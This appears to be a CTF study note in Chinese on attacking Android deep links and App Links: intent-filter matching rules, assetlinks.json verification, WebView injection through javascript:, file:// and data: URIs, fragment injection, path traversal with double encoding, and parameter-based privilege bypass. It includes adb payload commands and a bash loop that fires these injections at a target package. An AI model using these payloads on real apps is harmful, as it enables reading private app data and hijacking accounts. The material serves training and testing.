---
title: "CTF Mobile - Android Deep Link/App Links 与参数注入"
categories: ["mobile"]
topics:
  - "scheme/host/pathPrefix/pathPattern 匹配规则"
  - "autoVerify 与 assetlinks.json 校验失败路径"
  - "WebView 加载 deeplink 参数导致 JS 注入"
  - "fragment 注入与路径穿越"
  - "未校验参数导致的越权与业务绕过"
  - "adb am start -d 触发与抓包验证"
signals:
  - "AndroidManifest 中出现 <data android:scheme=\"ctf\" android:host=\"app\" android:pathPrefix=\"/open\">"
  - "adb shell am start -a android.intent.action.VIEW -d 'scheme://host/path' 可直接拉起应用且无选择器"
  - "代码出现 WebView.loadUrl(getIntent().getData().getQueryParameter(\"url\"))"
  - "logcat 打印完整 deeplink URI 且 query 中含 token/sign 参数"
  - "仓库或 assets 内存在 assetlinks.json 但未被部署到 /.well-known/"
  - "WebView 加载 file:///data/data/<pkg>/ 或 javascript: 前缀的地址"
  - "deeplink 参数被直接传入 new File(getFilesDir(), param)"
  - "浏览器打开链接出现「在应用中打开」选择器，说明 autoVerify 未通过"
load_when: "应用注册了自定义 scheme 或 App Links、需要从外部链接构造参数注入/越权时加载本文"
---

# CTF Mobile - Android Deep Link/App Links 与参数注入

> **适用版本**：Android 6.0（API 23，autoVerify 引入）–Android 15（API 35）；Android 12 起未验证的 web intent 默认交浏览器处理
> **最后更新**：2026-12-13
> **覆盖**：data 匹配规则、assetlinks.json 校验、WebView 参数注入与 JS 执行、fragment 注入、路径穿越越权、am start 复现
> **参考**：Android Developers《Deep linking》《Verify Android App Links》《`<data>` element》、Digital Asset Links 文档、OWASP MASTG

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- 看到 `<data android:scheme="myapp" android:host="open" android:pathPrefix="/pay">` → 自定义 scheme 的 deeplink，任何应用都能声明同一 scheme，抢占与伪造成本为零。
- 看到 `android:autoVerify="true"` 与 http/https scheme 同时出现 → App Links 路线，先查 `pm get-app-links` 的 state，未 verified 时"静默打开"不成立。
- 看到 scheme 是 `http`/`https` 但 `autoVerify` 缺失 → 退化为普通 deeplink，浏览器会弹选择器，但攻击者仍可诱导用户点"用应用打开"。
- 看到 `loadUrl(` 的参数来自 `getIntent().getData()` → WebView 注入面成立，重点看 `setJavaScriptEnabled` 与 `addJavascriptInterface`。
- 看到 `getQueryParameter("url")` 后未经 `Uri.parse` 校验直接 `loadUrl` → 可用 `javascript:` 或 `file://` 前缀直接换协议，是最常见的 JS 注入形态。
- 看到参数被拼进 `new File(...)` 或 `FileInputStream(...)` → 路径穿越候选，`../` 能否上跳取决于有没有 `getCanonicalPath` 校验。
- 看到 `Uri.decode` 被调用两次（或 `URLDecoder.decode` 与 `Uri.decode` 混用）→ 双重编码绕过点，`%252e%252e%252f` 可在一次解码后还原。
- 看到 deeplink 参数里有 `token`、`sign`、`redirect`、`callback` 这类名字 → 优先做越权与开放重定向，比挖内存漏洞收益高。
- 看到 `android:host="*.example.com"` → 通配子域，任一子域被接管即可通过 App Links 校验。
- 看到 `pathPattern` 里出现 `.*` 或 `*` → 匹配范围比字面宽，注意端点尾部是否还能追加 `/../`。
- 看到应用的 `intent-filter` 带 `android:priority` 且与另一应用同 scheme/host → 隐式解析顺序不稳定，测两台设备可能结果不同。
- 看到 `onNewIntent` 里再次 `setIntent(intent)` 并解析 data → 应用在前台时也能被外部链接重新投喂参数，不必冷启动。
- 看到 `<data>` 只写了 `android:mimeType` 而没有 scheme → 这类 filter 只接受带 type、无 URI 的 Intent，deeplink 打不进去，别浪费时间。
- 看到 Activity 的 `exported="false"` 但仍有 http/https 的 data 声明 → App Links 在系统层走的是隐式解析，导出与否不影响外部浏览器唤起，判据是 `am start -d` 仍能命中。

**决策：看到 X 就做 Y**

| 场景 | 判据 | 动作 |
| --- | --- | --- |
| 自定义 scheme | `<data android:scheme>` 非 http/https | 直接 `am start -a VIEW -d` 触发，无需浏览器与用户确认 |
| App Links 未验证 | `pm get-app-links` 显示 `none`/`denied` | 改走浏览器选择器诱导，或用 `am start` 显式投递（绕开校验） |
| 参数进 WebView | `loadUrl` 参数来自 `getData()` | 试 `javascript:`、`file://`、`data:` 三种协议替换 |
| 参数进文件路径 | `new File(base, param)` | 试 `../../shared_prefs/x.xml` 与双重编码 |
| 参数进网络请求 | 参数拼进 URL/Header | 抓包看是否回显到响应，判断 SSRF/开放重定向 |
| 只有 path 可控 | 参数在 path 段而非 query | 试 `pathPrefix` 尾部穿越与 `;` 参数截断 |

**补测清单（按序执行，命中即止）**

1. `aapt2 dump xmltree app.apk --file AndroidManifest.xml | grep -A8 "<data"` 把 scheme/host/path 全量抄下来，别靠肉眼扫。
2. `adb shell pm get-app-links <pkg>` 记录每个域名的 state，区分"已验证/未验证/被用户拒绝"。
3. 用 `am start -W -a android.intent.action.VIEW -c android.intent.category.BROWSABLE -d "<uri>"` 逐个 scheme 试，确认哪个能落地。
4. `adb logcat -c` 后重放一次，`adb logcat -d | grep -i "<pkg>\|deeplink\|uri"` 看应用是否把完整 URI 打出来。
5. 对每个 query 参数做一次"删掉/改值/加长度"的三组对照，观察界面与日志差异，定位真正被消费的参数。
6. 若响应里出现 HTML/JS 片段，立刻查 `setJavaScriptEnabled` 与 `addJavascriptInterface`，判断能否升级为代码执行。
7. 记录每个 payload 的"是否拉起、落到哪个 Activity、日志有无回显"三列，作为写 wp 的证据表。
8. 最后用浏览器真实点一次链接（而不是只用 `am`），确认用户交互路径与 adb 路径的行为差异。

## 核心知识点

### data 匹配规则：scheme/host/path

- `<data>` 的七个属性是 `scheme`、`host`、`port`、`path`、`pathPrefix`、`pathPattern`、`mimeType`，同一 filter 内多个 `<data>` 是"并集"，同一 `<data>` 内多个属性是"交集"。
- `scheme` 必须与 Intent 的 scheme 完全一致（大小写不敏感）；只写 scheme 不写 host 时，任意 host 都能匹配。
- `host` 支持 `*.example.com` 形式的前缀通配，`*` 单独作为 host 在部分版本可用，但浏览器与 App Links 校验不放行这种写法。
- `path` 精确相等；`pathPrefix` 只做前缀比较，因此 `/open` 能匹配 `/open/../../etc`；`pathPattern` 支持 `*`（任意长度）与 `.`（单字符）通配，`\` 用于转义。
- path 系列属性只有在 scheme 与 host 同时给出时才有匹配意义，只写 path 的 filter 在解析时会被忽略。
- `<data>` 未声明的维度等于通配，所以"只写 scheme"的 filter 对 `myapp://anything/any/path` 全部成立，这是最容易被写宽的一种。
- 匹配发生在 `IntentFilter.matchData`：先比 scheme，再比 host/port，最后比 path，任一层不匹配即整体失败。
- `mimeType` 与 scheme 同时声明时必须都匹配；带 `type` 的 Intent 不会命中只声明 scheme 的 filter。
- `port` 省略表示任意端口，写 `80` 则只匹配显式 `:80`，`http://host`（无端口）与 `http://host:80` 在部分实现里被视为不同。
- `android:priority` 在多个应用声明同一 deeplink 时决定隐式解析顺序，0 是默认值，负数优先级基本等于弃权。
- `am start -d` 不带 `-c` 时也算隐式调用，但对带 `BROWSABLE` 的 filter 通常能命中；浏览器发起的 Intent 一定带 `BROWSABLE`。
- Intent 的 data 若带 `//` 但 host 为空（`myapp:///path`），`getHost()` 返回 null，很多 `equals` 校验会直接放过。
- 同一条 Intent 里 `data` 与 `type` 同时存在时，`<data>` 的 scheme 与 mimeType 都要匹配，写题时别只改 type。

| 声明形态 | 能匹配的 URI | 常见误判 |
| --- | --- | --- |
| 只写 scheme | `myapp://任意/任意` | 以为只能匹配固定 host |
| scheme+host | `myapp://open/任意` | 以为 path 也受限 |
| scheme+host+pathPrefix | `/open` 前缀全部命中 | 以为 `/open/../x` 不命中 |
| scheme+host+pathPattern | 支持 `*`/`.` 通配 | 把 `.` 当成字面点号 |
| 只写 mimeType | 无 URI、只有 type 的 Intent | 拿 deeplink 硬打 |
| 多个 `<data>` | 并集，任一命中即可 | 误以为要同时满足 |

```xml
<!-- 常见三种写法，匹配强度依次递增 -->
<data android:scheme="myapp"/>                                   <!-- 任意 host/path -->
<data android:scheme="myapp" android:host="open"/>               <!-- 固定 host -->
<data android:scheme="myapp" android:host="open"
      android:pathPrefix="/pay" android:pathPattern="/pay/.*"/>    <!-- 固定前缀+模式 -->
```

### autoVerify 与 assetlinks.json 校验

- `android:autoVerify="true"`（API 23 起）让系统在安装时对 http/https 的 host 做 Digital Asset Links 校验，通过后该域名的链接默认交给应用。
- 校验文件固定为 `https://<host>/.well-known/assetlinks.json`，必须是 HTTPS 443、不能重定向、`Content-Type: application/json`、无需认证。
- 文件内容是数组，元素含 `relation: ["delegate_permission/common.handle_all_urls"]` 与 `target: {namespace: "android_app", package_name, sha256_cert_fingerprints}`。
- 指纹是签名证书 DER 的 SHA-256（小写十六进制、无冒号），不是 APK 文件的哈希；调试包与发布包指纹不同，这是本地验证失败的常见原因。
- 任一 host 校验失败不会导致其它 host 失效？实际是"按 host 粒度记录 state"，一个域名失败只影响该域名的静默打开。
- 校验失败的应用仍能被打开：浏览器会弹"在应用中打开"选择器，`am start` 显式投递也不受 state 限制——所以"未验证"不等于"不可利用"。
- Android 12（API 31）起，targetSdk>=31 的应用对未验证的 web intent 不再静默接管，默认交浏览器处理；这条让老包的 App Links 利用窗口更宽。
- `pm get-app-links <pkg>` 的 state 有 `none`、`verified`、`approved`、`denied`、`legacy_failure` 等，`denied` 通常是用户手动改过默认打开方式。
- `pm verify-app-links --re-verify <pkg>` 可重新触发校验，改完 assetlinks.json 后不用重装就能验证，但 CDN 缓存会导致"文件已改、校验仍失败"。
- 校验通过后，`dumpsys package domain-preferred-apps` 能看到该包与域名的绑定关系，这是判定"是否真接管"的权威来源。
- 指纹可以写多个（多签名/密钥轮转场景），任一匹配即通过，所以"只换了一个指纹"不代表校验失败。
- Play App Signing 会让本地 keystore 指纹与线上签名证书不一致，本地验证失败但线上通过，这是"明明配了却不生效"的经典原因。

### WebView 加载 deeplink 参数导致 JS 注入

- 典型 sink：`webView.loadUrl(getIntent().getData().getQueryParameter("url"))`，参数完全可控且没有任何协议白名单。
- 前提是 `setJavaScriptEnabled(true)`（API 17 起默认 false，多数业务为跑 H5 会打开），否则 `javascript:` 不会执行。
- 三种协议替换最有效：`javascript:alert(document.cookie)`、`file:///data/data/<pkg>/shared_prefs/x.xml`、`data:text/html,<script>...</script>`。
- `javascript:` URL 在 `loadUrl` 时于当前页面上下文执行，能读 `document.cookie`、调用已注入的 JS Bridge（`addJavascriptInterface` 暴露的方法）。
- JS Bridge 的方法必须带 `@JavascriptInterface` 注解（API 17+），否则不可达；反射拿到 bridge 对象名后可直接调其方法读写本地数据。
- 若 WebView 设置了 `WebViewClient.shouldOverrideUrlLoading` 做域名白名单，`javascript:` 通常不经过该回调，白名单形同虚设。
- `setAllowFileAccessFromFileURLs` 与 `setAllowUniversalAccessFromFileURLs` 自 API 16 起默认 false；但 `setAllowFileAccess` 在 targetSdk<30 时默认 true，仍可 `file://` 读应用目录。
- targetSdk>=30 时 `setAllowFileAccess` 默认 false，`file://` 直接失效，此时改走 `content://` 或 `data:` 路径。
- `WebView.setWebContentsDebuggingEnabled(true)` 打开的包可 `chrome://inspect` 直接调试，做题时等于给了个控制台。
- `loadUrl` 拼参前若只做了 `startsWith("http")` 校验，`httpjavascript:`、`HTTP://` 之类变形能绕过，必须用 `Uri.parse(...).getScheme()` 精确比较。
- 打开 JS 的包上可先用 `chrome://inspect` 确认 WebView 版本与页面上下文，再决定 `javascript:` 还是 `data:` 更稳。
- `evaluateJavascript` 与 `loadUrl("javascript:...")` 都会执行，但前者没有导航语义，`shouldOverrideUrlLoading` 完全看不到，适合做隐蔽验证。

```java
// 危险 sink 与可用的协议替换清单（按命中率排序）
webView.getSettings().setJavaScriptEnabled(true);
webView.addJavascriptInterface(new Bridge(), "bridge");   // 暴露给 JS 的对象名
webView.loadUrl(getIntent().getData().getQueryParameter("url"));
// 依次尝试：javascript:alert(1) / data:text/html,<script> / file:///data/data/<pkg>/...
//            / content://<provider>/... / http://127.0.0.1:<port>/
```

### fragment 注入与 hash 传递

- deeplink 的 fragment 段不会被发送到服务端，但会被前端 JS 通过 `location.hash` 读取，若前端把 hash 拼进 `innerHTML` 就是 DOM XSS。
- Android 侧常见写法 `loadUrl(url + "#" + param)`，攻击者用 `#javascript:` 让拼接结果变成非法但可执行的 URL，具体效果取决于 WebView 版本。
- 历史坑：`PreferenceActivity` 子类若导出，可通过 Intent extra `:android:show_fragment` 指定任意 Fragment 类加载，extra 键就是 `EXTRA_SHOW_FRAGMENT`。
- 上述行为的判据是 `am start -n <pkg>/.SettingsActivity --es ":android:show_fragment" "com.x.Y"` 后界面结构变化或崩溃栈出现该 Fragment。
- 新版框架已对 `show_fragment` 做包内限制，但自研的"按参数反射加载 Fragment"逻辑仍是同类问题，搜索 `Class.forName(getStringExtra(` 可定位。
- Fragment 注入的价值在于"加载一个本不该被外部触发的界面"，常用来绕过登录页直接进设置页读 token。
- hash 型注入在 `shouldOverrideUrlLoading` 里通常看不到（不触发导航），只能用 `evaluateJavascript` 或前端断点验证。
- 若 hash 被 `loadUrl(url + "#" + p)` 拼接，`#` 之后的第二个 `#` 会被截断，可用 `%23` 保留原意，这类细节决定 payload 能否落地。

### 路径穿越与未校验参数

- 危险写法：`new File(getFilesDir(), getQueryParameter("name"))`、`openFileInput(param)`、`getExternalFilesDir(param)`。
- `../` 能上跳的前提是拼接后未做 `getCanonicalPath().startsWith(base)` 校验；只做 `contains("..")` 过滤可用 `%2e%2e%2f` 绕过。
- 双重解码场景：框架层 `Uri` 已解一次，业务又 `Uri.decode` 一次，`%252e%252e%252f` 在第二次解码后变成 `../`。
- `Uri.getPath()` 与 `getEncodedPath()` 返回值不同，前者已解码，后者保留 `%xx`；用错方法会让"看起来安全"的校验失效。
- 写文件型 deeplink（`export?name=x&data=y`）若路径可控，可覆盖 SharedPreferences 让校验分支短路，比读文件更彻底。
- 未校验参数的越权形态：`/transfer?to=<attacker>&amount=100`、`/admin?role=admin`、`/profile?uid=1001`，靠"参数决定对象"而非"会话决定对象"。
- 判定越权是否成立，要看服务端是否二次校验；客户端 deeplink 只是入口，真正的判据是响应里出现了别人的数据。
- `token` 出现在 query 且被 `logcat` 打印，是"日志泄露"型失分点，也是拿分点：`adb logcat | grep -i token` 常能捡到。
- 拼接路径前若做了 `Uri.parse(param).getLastPathSegment()`，`..` 会被当成最后一段保留下来，仍然能穿越，别以为取了段名就安全。

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 规范/语义层（`<data>` 匹配与 App Links 校验模型是否仍成立）｜L2 实现/库层（autoVerify、WebView 安全默认值、PendingIntent 可变性的版本行为）｜L3 工具/环境层（`am start`、`pm get-app-links`、抓包与代理）｜L4 题型/出题层（改参数读文件还是 WebView + JS Bridge）；L1 不动，L2 在 targetSdk 30 与 31 两道坎上各改过一次默认值。
- **L1｜`<data>` 的匹配语义**：仍然成立。scheme/host/path/pathPrefix/pathPattern 的"同 filter 并集、同 data 交集"规则在 Android 16（API 36）未变；`pathPrefix` 只做前缀比较，所以 `/open/../../` 仍能命中 `/open`，这是本文所有绕过的地基。
- **L2｜`autoVerify` 与 assetlinks.json**：条件可用。API 23 引入、Android 16 上仍按 host 粒度记 state，文件必须 HTTPS 443、无 302、`Content-Type: application/json`；CDN 缓存导致的"文件已改校验仍失败"依旧，改完要 `pm verify-app-links --re-verify` 再判。
- **L2｜Android 12 的未验证 web intent**：仍然成立。targetSdk 31+ 的应用对未验证域名不再静默接管，默认交浏览器；这反而让 `am start` 显式投递成为 CTF 里最稳的触发方式，也是"未验证不等于不可利用"的依据。
- **L2｜WebView 的 `javascript:` 与 `file://`**：窗口收窄。`setAllowFileAccess` 自 targetSdk 30（Android 11）默认 false，`file://` 在 Android 14/15/16 上基本失效；`javascript:` 仍可用但要求 `setJavaScriptEnabled(true)`，替代是 `data:text/html` 或 `content://`。
- **L2｜`addJavascriptInterface` 的注解约束**：仍然成立。API 17 起的 `@JavascriptInterface` 限制在 Android 16 未变，反射拿到 bridge 对象名仍是读本地数据的正路；高 targetSdk 的包常混淆 bridge 名，`jadx` 搜注解比盲猜对象名快。
- **L3｜`am start -a VIEW -c BROWSABLE -d`**：仍然成立。Android 14/15 上仍是最可靠的 deeplink 触发方式，`-W` 可拿 `Status: ok`；`Activity not found` 多半是缺 category 或 scheme 大小写不符，补 `-c` 后重试即可。
- **L3｜Android 14 的隐式 mutable PendingIntent**：窗口收窄。targetSdk 34 起隐式 Intent 加 `FLAG_MUTABLE` 直接抛异常；"改写 PendingIntent 里的 URI 再转发"的链在 14+ 镜像上要先确认能否显式指定组件，否则整条链失效。
- **L3｜抓包与 `http_proxy`**：条件可用。`settings put global http_proxy` 在 Android 14/15 上仍可用，但高 targetSdk 的包普遍禁明文并做 pinning；抓不到就退回 `dumpsys activity top` 加 `run-as` 取应用内落盘，别在证书上无限纠缠。
- **L3｜`intent://` 与 Chrome**：条件可用。`intent://host/path#Intent;scheme=...;package=...;end` 免选择器唤起在 Android 14/15 的 Chrome 上仍可用，但部分版本对 `S.` extra 与 package 校验变严，失败就退回自定义 scheme 加 `am start`。
- **L4｜题型**：仍然成立。2023–2026 的 deeplink 题从"改参数读文件"转向"WebView + JS Bridge 取 token"，路径穿越只剩低 targetSdk 老包；先看 targetSdk 再选 payload 是当前最省时的分流。
- **验证**：`adb shell pm get-app-links <pkg>` 对目标域名显示 `verified`，且 `adb shell am start -W -a android.intent.action.VIEW -c android.intent.category.BROWSABLE -d "<uri>"` 后 `dumpsys activity top` 的 resumed Activity 与清单里该 data 的组件一致，才算路由与接管同时成立。

## 攻击链与解题流程

### Step 1 — 提取 deeplink 声明

**目的**：拿到全部 scheme/host/path 组合与 autoVerify 状态，决定走自定义 scheme 还是 App Links。
**命令**：`aapt2 dump xmltree app.apk --file AndroidManifest.xml > m.txt && grep -B3 -A10 "android:scheme" m.txt`
**失败分支**：清单被混淆（data 值走 `@string/` 引用）→ 用 `aapt2 dump resources app.apk` 反查字符串；仍读不到 → `jadx` 搜 `addIntentFilter`? 不存在此 API，改搜动态注册的 `registerReceiver`/`setComponent`，或直接用 `am start` 盲扫常见 scheme。

### Step 2 — 无害触发确认落点

**目的**：确认哪个 URI 真能拉起应用，以及落到哪个 Activity，避免在错误的 scheme 上耗时间。
**命令**：`adb shell am start -W -a android.intent.action.VIEW -c android.intent.category.BROWSABLE -d "myapp://open/pay?x=1"`，配合 `adb shell dumpsys activity top | head -20`
**失败分支**：返回 `Activity not found` → scheme 拼写/大小写或需要 `-c BROWSABLE`；返回 `Status: ok` 但界面无变化 → 换 `dumpsys activity activities | grep mResumedActivity` 看真实栈；多种 scheme 都存在时写循环批量试。

### Step 3 — 参数面 fuzz

**目的**：定位哪个参数被真正消费，以及它进入的是 WebView、文件路径还是网络请求。
**命令**：`for p in url redirect next file path name; do adb shell am start -a android.intent.action.VIEW -d "myapp://open/pay?$p=AAA"; sleep 1; done`，每轮后 `adb logcat -d | tail -20`
**失败分支**：日志无输出（release 包关日志）→ 用 mitmproxy 抓包看请求里是否带该参数；参数被忽略 → 换 path 段注入（`/pay/AAA`）；全都不动 → 可能走 `onNewIntent`，先在应用前台时重发。

### Step 4 — 升级为注入或越权

**目的**：把"参数可控"变成可观测的效果：JS 执行、私有文件读取、他人数据返回。
**命令**：`adb shell am start -a android.intent.action.VIEW -d 'myapp://open/web?url=javascript:document.title="pwned"'`；文件型用 `...?name=../../shared_prefs/config.xml`。
**失败分支**：`javascript:` 被拦 → 试 `JaVaScRiPt:`、`%6aavascript:`、`data:text/html,<script>`；`file://` 失效（targetSdk>=30）→ 改 `content://` 或让 WebView 加载 `http://127.0.0.1`；穿越失败 → 试 `%2e%2e%2f` 与二次编码。

### Step 5 — 抓包与证据固化

**目的**：证明链路完整可复现，并产出写 wp 需要的请求/响应与日志片段。

```bash
# 抓包前置：设置代理 → 重放 → 复原，别忘了最后一步
adb shell settings put global http_proxy 10.0.2.2:8080
adb shell am start -W -a android.intent.action.VIEW -d 'myapp://open/web?url=http://evil/1'
adb shell settings put global http_proxy :0
```
**命令**：`mitmproxy -p 8080` + `adb shell settings put global http_proxy 10.0.2.2:8080`，重放 Step 4 的 URI，`adb shell settings put global http_proxy :0` 复原。
**失败分支**：抓不到（证书 pin 或明文被禁）→ 先看 `network_security_config`，必要时 `frida -U -f <pkg> -l unpin.js`；只有本地效果没有网络请求 → 用 `dumpsys activity top` + 应用内文件 `run-as` 读取作为证据。

## 常见变体与绕过

- **scheme 抢占**：任意应用可声明同一自定义 scheme；判据是安装攻击包后同一 URI 弹出选择器或直接落到攻击包。
- **autoVerify 失败的降级**：校验未过仍可由浏览器"用应用打开"；判据是 `pm get-app-links` 为 `none` 但点击链接仍能进应用。
- **pathPrefix 尾部穿越**：`/open/../../` 仍满足前缀；判据是 `/open/..%2f..%2fadmin` 命中了 `/admin` 对应逻辑。
- **双重编码**：`%252e%252e%252f` 经两次解码还原为 `../`；判据是原始 payload 被拒、编码后成功。
- **fragment 注入**：`#javascript:` 拼进 `loadUrl` 的参数尾部；判据是 `location.hash` 出现在页面脚本可控位置。
- **intent:// 直达**：浏览器用 `intent://host/path#Intent;scheme=myapp;package=com.x;end` 免选择器唤起；判据是 Chrome 地址栏直接打开即跳转。
- **子域通配接管**：`*.example.com` 中任一子域失守即可过校验；判据是 `pm get-app-links` 对伪造子域显示 verified。
- **open redirect 中转**：deeplink 的 `url` 参数直接进 WebView，跳转到攻击者域后再由 JS Bridge 回读；判据是 WebView 当前 URL 变成外部域且 bridge 仍可调。
- **onNewIntent 重投喂**：应用在前台时再发一次 deeplink，前置校验只跑一遍；判据是二次投递后状态被改写。
- **`;` 参数截断**：`myapp://open/pay;amount=0` 在部分路由实现里被当作矩阵参数；判据是正常参数被覆盖。
- **host 大小写与尾点**：`EXAMPLE.com.` 在部分解析器里与 `example.com` 等价；判据是改写大小写后仍命中同一 filter。
- **无 host 的三斜杠**：`myapp:///path` 的 `getHost()` 为 null，`equals` 校验直接放过；判据是带三斜杠的 URI 仍进入业务逻辑。

## 工具与脚本模板

- `aapt2 dump xmltree app.apk --file AndroidManifest.xml`：抄全 data 声明，`-A` 变体可看属性顺序。
- `apkanalyzer manifest print app.apk`：清单可读化，兼容性兜底。
- `jadx -d out app.apk` + `grep -rn "loadUrl\|getQueryParameter\|openFileInput"`：定位 sink。
- `adb shell am start -W -a android.intent.action.VIEW -c android.intent.category.BROWSABLE -d "<uri>"`：标准触发方式，`-W` 等结果。
- `adb shell pm get-app-links <pkg>`：看每个域名的校验状态，App Links 题必跑。
- `adb shell pm verify-app-links --re-verify <pkg>`：改完 assetlinks 后重校验，省一次重装。
- `adb shell dumpsys package domain-preferred-apps`：权威的域名-应用绑定表。
- `curl -sI https://<host>/.well-known/assetlinks.json`：确认 Content-Type 与是否 302。
- `mitmproxy -p 8080`：抓 deeplink 触发的网络请求，配合 `http_proxy` 设置。
- `frida -U -f <pkg> -l hook.js`：hook `loadUrl`/`shouldOverrideUrlLoading` 看真实入参。
- `drozer` 的 `app.activity.start --action android.intent.action.VIEW --data-uri "<uri>"`：免手拼 am 参数。
- `apkanalyzer dex packages app.apk`：确认是否壳包，决定要不要先脱壳再找 sink。
- `adb shell cmd package query-activities -a android.intent.action.VIEW -d "<uri>"`：看同一 URI 的候选应用，判断抢占面。
- `curl -s https://<host>/.well-known/assetlinks.json | jq .`：格式化看 target/relation 结构，`jq` 缺失时用 `python -m json.tool`。

```bash
# 一次跑完全部 deeplink 变体，逐条看 logcat 落点
PKG="com.example.app"; BASE="myapp://open/pay"
adb logcat -c
for u in \
  "$BASE?url=javascript:alert(1)" \
  "$BASE?url=file:///data/data/$PKG/shared_prefs/x.xml" \
  "$BASE?name=../../shared_prefs/x.xml" \
  "$BASE?url=%256aavascript:alert(1)" \
  "$BASE#javascript:alert(1)" ; do
  echo "== $u"
  adb shell am start -W -a android.intent.action.VIEW -d "$u" >/dev/null
  adb logcat -d -t 30 | grep -iE "WebView|Uri|$PKG" | tail -5
done
```

```python
# 依赖：pip install requests；校验 assetlinks.json 是否满足 App Links 要求
import requests
host = "example.com"
url = "https://%s/.well-known/assetlinks.json" % host
r = requests.get(url, allow_redirects=False, timeout=10)   # 有 302 即校验必失败
print("status=%s ctype=%s len=%s" % (r.status_code, r.headers.get("Content-Type"), len(r.content)))
for st in r.json():
    print(st.get("relation"), st.get("target", {}).get("package_name"),
          st.get("target", {}).get("sha256_cert_fingerprints"))
```

- 指纹要用 `keytool -list -v -keystore release.jks` 里的 SHA256 对照，别拿 APK 文件哈希比对。
- 若 `requests` 被代理环境拦住，加 `proxies={"https": None}` 或改用 `curl --noproxy '*'`。

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `am start -d` 报 `Activity not found` | 缺 `-c BROWSABLE` 或 scheme 大小写不符 | 补 category，或按清单原样抄 scheme |
| 点击链接只弹浏览器 | autoVerify 未通过或 targetSdk>=31 | 用 `am start` 显式投递，或改测自定义 scheme |
| assetlinks.json 返回 200 但仍校验失败 | Content-Type 非 `application/json` 或有 302 | `curl -I` 看头，修正 CDN 规则后 `--re-verify` |
| WebView 里 `javascript:` 不执行 | 未 `setJavaScriptEnabled(true)` | 改用 `data:text/html` 或找已开启 JS 的页面 |
| `file://` 读取为空 | targetSdk>=30 默认关闭 file access | 改 `content://` 或先看 `setAllowFileAccess` 是否被显式打开 |
| 穿越 payload 被拒 | 只过滤了 `..` 字面量 | 试 `%2e%2e%2f`、`%252e%252e%252f`、`....//` |
| 抓不到请求 | 证书 pin 或 QUIC | 先看 security config，再考虑禁用 QUIC 或 unpin |
| 同一 URI 在两台设备落到不同应用 | 隐式解析顺序依 priority 与包名稳定排序，不保证一致 | 记录设备型号与 Android 版本，别把一次结果当定论 |
| 浏览器点链接无反应 | 链接未在用户手势中打开或被 CSP 拦截 | 换 `am` 或地址栏直接输入，排除页面层拦截 |

- 验证：`dumpsys activity top` 的 resumed Activity 与清单里该 data 对应的组件一致，才算 deeplink 真正路由到位。
- 验证：`pm get-app-links` 对目标域名显示 `verified`，才算"静默接管"成立；显示 `none` 只能算"可诱导打开"。
- 验证：`javascript:` payload 执行后 `document.title`/`console` 有可观测变化，才算 JS 注入成功而非被 WebView 静默丢弃。
- 验证：读到的文件内容与 `run-as <pkg> cat` 一致，才算穿越到私有目录而非读了个空壳。
- 验证：把 deeplink 的 host 换成不存在的域后效果消失，才算证明走的是 deeplink 路由而非其它入口。
- 验证：同一 payload 在冷启动与 `onNewIntent` 两条路径上都复现，才算排除"只在校验前生效"的偶然。

## 进阶方向

- 用 `pathPattern` 的正则语义做系统化 fuzz：枚举 `*`、`.`, `\` 组合，找出比字面更宽的匹配边界。
- 在 Android 12/13/14 三档上对比同一未验证域名的打开行为，量化 targetSdk 与系统版本各自的影响。
- 研究 `pm set-app-links-user-selection` 的用户选择状态机，验证"用户点过一次浏览器后是否永久失去静默接管"。
- 构造带 `intent://` 的浏览器 payload，测试 Chrome 不同版本对 `S.` extra 与 `package=` 的处理差异。
- 把 WebView 的 `shouldOverrideUrlLoading` 返回值做成真值表，验证哪些 scheme 会被回调漏掉。
- 研究 `data:text/html` 在 targetSdk 30+ 下与 `origin` 的关系，判断能否绕过基于 origin 的校验。
- 对 assetlinks 的 CDN 缓存做时间测量，验证"改文件后多久生效"，为比赛现场改配置提供依据。
- 统计主流 App 的 `<data>` 声明写法分布，找出"只写 scheme"这种过宽声明的实际比例。

## 参考来源

- Android Developers《Deep linking》（自定义 scheme 与 intent-filter 写法）：https://developer.android.com/training/app-links/deep-linking （访问于 2026-12-13）
- Android Developers《Verify Android App Links》（autoVerify 与 assetlinks.json）：https://developer.android.com/training/app-links/verify-android-applinks （访问于 2026-12-13）
- Android Developers《`<data>`》元素（scheme/host/pathPattern 语义）：https://developer.android.com/guide/topics/manifest/data-element （访问于 2026-12-13）
- Android 12 行为变更（未验证 web intent 的解析变化）：https://developer.android.com/about/versions/12/behavior-changes-12 （访问于 2026-12-13）
- Google Digital Asset Links 文档与语句格式：https://developers.google.com/digital-asset-links/v1/getting-started （访问于 2026-12-13）
- Android Developers《WebView》参考（loadUrl 与安全设置）：https://developer.android.com/reference/android/webkit/WebView （访问于 2026-12-13）
- Android Developers《WebSettings》参考（JS、file access 默认值）：https://developer.android.com/reference/android/webkit/WebSettings （访问于 2026-12-13）
- OWASP MASTG（平台交互与 WebView 测试项）：https://mas.owasp.org/MASTG/ （访问于 2026-12-13）
